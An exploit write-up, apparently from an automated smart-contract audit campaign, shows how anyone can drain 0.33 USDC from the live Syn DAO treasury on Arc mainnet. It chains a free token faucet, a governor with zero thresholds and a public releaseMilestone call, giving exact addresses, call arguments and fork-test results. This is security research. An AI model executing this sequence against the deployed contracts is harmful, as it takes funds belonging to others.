# Syn DAO — zero-threshold governance + permissionless Treasury release drains 0.33 USDC

- **Target:** Syn DAO (`syn-dao`, queue rank 1944, category Treasury Manager, track `farm-leverage`)
- **Chain:** Arc mainnet, chain id **5042**
- **Pinned block:** **38,691,889** (`0x520bfb951a950b236df23625fa43843d66832f77fdce73b983ebb64c8043851a`, timestamp 1,798,439,122)
- **Verdict:** EXTRACTABLE / HIGH
- **Wave / agent:** 39 / 23
- **No EX number assigned** (parent assigns from EX-01).

## Affected contracts

| Contract | Address | Runtime | Exact-source status |
|---|---|---:|---|
| SynArcToken (sARC) | `0x8f4b429794ABa4607d177b100Cc5e481D22d0ad4` | 7,967 B, hash `0xba8cc34e...` | Sourcify exact pre-audit source (ERC20Votes, owner deployer) |
| SynArcGovernor | `0x4f76Fc6a76b16F58826739aC8EeCf7067FDE0025` | 7,742 B, hash `0xb2c0cdede...` | Sourcify exact pre-audit source (no proposal threshold, no quorum, arbitrary `votingDuration`, 2-day `executionDelay`) |
| SynArcTreasury | `0x8205e9782Fe54fD2aaD895b436B695db169F3d7B` | 21,478 B, hash `0x6b0601116...` | Sourcify exact pre-audit source (public `releaseMilestone`, `humanReviewThreshold = 50e6`) |
| Arc native USDC precompile | `0x3600000000000000000000000000000000000000` | 1,798 B | Canonical Arc USDC ERC20 interface; Treasury balance 330,000 micro-USDC (0.33 USDC) |
| Deployer / owner EOA | `0xE819090D7810D89f2E86e167d0b58425dEd745D8` | EOA (nonce 184 at pin) | Created all 13 SynArc contracts; holds 11,249,190 sARC |
| Faucet/onboarding distributors | `0xE819...` and `0xEc7273Db3146C20Baab06A71EBC591239fb68c37` | EOA | Sent 71 + 25 transfers of exactly 10 sARC; 73 holders currently hold exactly 10 sARC |

The deployed code matches the pre-audit `d56a94d` / `adf10cc` sources, **not** the later audit-fixed `c208996` / `d8a882d` revisions. The known open issues are therefore live on Arc mainnet: F-01/F-02/F-03 (zero threshold/quorum/voting delay), F-44 (permissionless `releaseMilestone` under 50 USDC), F-09 (owner instant branch), F-15/F-46 (agent/payee edge cases), etc.

## Bug / exploit path

The exploit combines three unprivileged facts that are each live at the pinned block:

1. **Free 10 sARC faucet.** The live site/API `https://www.syndaopro.xyz/api/faucet` is coded to send `10 * 10**18` sARC to any `0x` wallet on mainnet, no authentication, and its server has a valid signing key configured (`DEPLOYER_PRIVATE_KEY || AGENT_PRIVATE_KEY || FAUCET_PRIVATE_KEY`). Read-only probes:
   - `GET /api/faucet?wallet=0x...F00d&network=mainnet` → `{"eligible":true,"network":"mainnet","amount":10}`.
   - A deliberately invalid `walletAddress:"0x"` POST returns the post-key-check address-validation error `{"error":"Address \"0x\" is invalid."}`, not the missing-key error, proving the key check passed.
   - On-chain precedent: 73 holders at exactly 10 sARC; deployer sent 71 × 10 sARC on 2026-10-09 and holder `0xec7273...` sent 25 × 10 sARC on later dates.
2. **Zero governance thresholds.** `SynArcGovernor.propose` has no token threshold, no quorum, and attacker chooses `votingDuration` (set to 120s). After the attacker calls the public `delegate(attacker)` (ERC20Votes), `getPastVotes` at `snapshotBlock = block.number - 1` equals `10e18`; `castVote(proposalId, 1)` records `forVotes = 10e18`, `againstVotes = 0`. With `treasuryImpactValue = 330000` (< `largeWithdrawalThreshold = 50,000,000`), a simple majority (`for > against`) passes.
3. **Permissionless `releaseMilestone` in the old Treasury.** It is `public`, has no caller restriction, and below `humanReviewThreshold = 50,000,000` (50 USDC) a non-reviewer passes the human gate. `aiConfidenceScore` is attacker-supplied; `100 >= minConfidenceScore (80)`. The expected document hash is simply `keccak256(bytes(proposal.deliverableURI))`, and the URI is public attacker input. The old function derives order recipient/amount from `Governor.getProposalExecutionData(proposalId)` (state Succeeded), requires exact payee/amount match, and calls `safeTransfer(recipient, amount)`. It does **not** require the Governor to call `execute`, and does not require a private invoice.

### Sequence (4 attacker transactions after faucet claim)

1. Off-chain `POST /api/faucet` with fresh attacker wallet → 10 sARC (faucet pays gas).
2. Attacker `SynArcToken.delegate(attacker)` (public ERC20Votes).
3. Next block: `SynArcGovernor.propose("community grant","permissionless release proof","grant",120,330000,attacker,"https://attacker.example/proposal-evidence")` → proposal ID 171 (`proposalCount` 170 → 171).
4. Same block/next block: `castVote(171, 1)` → weight `10e18`.
5. Wait `120 + 172800 + 1` seconds (`state(171)` becomes `Succeeded = 4`).
6. Attacker calls `SynArcTreasury.releaseMilestone(171, 0, keccak256(uri), keccak256("attacker-invoice-1"), attacker, 330000, 100)`.
   - `_evaluateMatch`: `orderFound = true` from Governor state Succeeded; `orderRecipient = attacker`; `orderAmount = 330000`; `orderDocHash = keccak(uri)`; `payeeMatched = true`; `receiptMatched = true`; `amountMatched = true`; `confidenceOk = true`; `humanRequired = false` (330000 <= 50,000,000); `balanceOk = true` (usdcBalance = 330000).
   - `executedReleases[key] = true`; `proposalReleased[171] = true`; `usdcBalance -= 330000`; `safeTransfer(attacker, 330000)`.

A `Governor.execute(171)` + public `executeWithdrawal(1)` route also exists but queues USDC for 86,400s; direct `releaseMilestone` is shorter.

## Before / after state (fork-tested at block 38,691,889)

| State | Before | After |
|---|---:|---:|
| Attacker sARC | 0 | 10e18 (from faucet model) |
| Attacker voting weight at snapshot | 0 | 10e18 |
| Governor proposalCount | 170 | 171 |
| Proposal 171 state | nonexistent | Succeeded (4), then `proposalReleased[171] = true` |
| Treasury `usdcBalance` | 330,000 | 0 |
| Treasury actual USDC balance | 330,000 | 0 |
| Attacker USDC balance | 0 | 330,000 (0.33 USDC) |

PoC trace: `waves/wave_39/work/syn-dao/fuzz/evidence/poc_trace.log`; test `waves/wave_39/work/syn-dao/fuzz/test/SynDaoPoC.t.sol` PASS (1/1) with `forge test --fork-url https://rpc.mainnet.arc.io --fork-block-number 38691889 -vvvv`.

## Economics

- Gross extraction: **330,000 micro-USDC = 0.33 USDC**.
- Attacker gas: using observed Arc deployer fees at similar transactions: delegate ~0.00192 + propose ~0.01345 + castVote ~0.00186 + releaseMilestone ~0.02278 = **~0.040 USDC**. (Faucet server pays the sARC transfer gas.)
- Net: **~0.29 USDC** (net positive, ~7× gas). Requires ~0.04 USDC gas capital and a ~2-day wait; no flash loan, no role, no private key, no signature.
- Additional Treasury asset: **110,000 micro-EURC = 0.11 EURC** is held at the real mainnet EURC `0xbEf5f6d51CB62b58e6A8f77868681825C6fe21c1` (validated `symbol()="EURC"`, `balanceOf(Treasury)=110000`), **but** the immutable `Treasury.eurcToken` pointer is the testnet address `0x89B50855...` which has **no code on Arc mainnet**; `eurcBalance = 0`, and the old Treasury's `releaseMilestone` only pays USDC. That 0.11 EURC is therefore not attacker-extractable through this path and is excluded from the net.
- Owner (`0xE819...`) is the only privileged party; `Treasury.pause()` is currently false. Owner could pause after observing a proposal (emergency mitigation), but no admin role is needed by the attacker and the path succeeds in the current unpaused state. Owner cannot cancel a Succeeded/Active proposal; the direct `releaseMilestone` path also bypasses the queued-withdrawal cancellation path.

## Why this is not a boundary/privileged path

- Faucet is a public HTTP endpoint; no auth; 10 sARC is sufficient despite the website's "minimum 1 sARC" text.
- `propose`, `castVote`, `delegate` are public; `releaseMilestone` is public and has no caller check under 50 USDC.
- `executionDelay` 2 days is a time delay, not a capital/oracle/role blocker; the attacker can simply wait.
- The tiny amount is irrelevant to the extractability rule: net is positive after observed gas.

## Proof / reproduction

```
cd research/campaigns/remaining-defi-categories/waves/wave_39/work/syn-dao/fuzz
forge test --fork-url https://rpc.mainnet.arc.io --fork-block-number 38691889 -vvvv
```

The Foundry test uses actual deployed bytecode for Token/Governor/Treasury and mints/transfers state facts:
- Faucet transfer is modeled with `vm.prank(DEPLOYER)` because the faucet signer is off-chain; the live endpoint and on-chain 10-sARC precedent are documented in `work/syn-dao/evidence/faucet_evidence.md`.
- Arc's native USDC system precompile at `0x1800...` returns `OpcodeNotFound` in revm, so the test etches a minimal two-function ERC20 at the canonical USDC address `0x3600...` and seeds the exact pinned 330,000 balance. No SynArc contract code is altered; the trace shows `releaseMilestone` calling `0x3600...::transfer(attacker,330000)` with the correct arguments.

## Residual risks / notes

- Mainnet funds are dust: 0.33 USDC. This is a real permissionless drain but economically tiny at current TVL; value grows if users deposit into the same Treasury.
- Treasury `owner` is a single EOA (deployer). Owner pause/key compromise is excluded as privileged; owner could front-run the 2-day delay by pausing.
- CEO/agent `0x88Bd...` is an EOA with no code on mainnet; `0x35630d...` code is an EIP-7702 delegation designator, not a SynArc contract.
- Full discovery: deployer EOA `0xE819...` nonce 184; 13 direct contract creations (nonces 0,1,2,151-160): Treasury, Token, Governor + 10 identical Crowdfund escrows (4,412 B runtime hash `0x8edcaf...`). All 10 escrows hold 0 native/ERC20 at pin. No factories; no other value-holding SynArc deployment found.
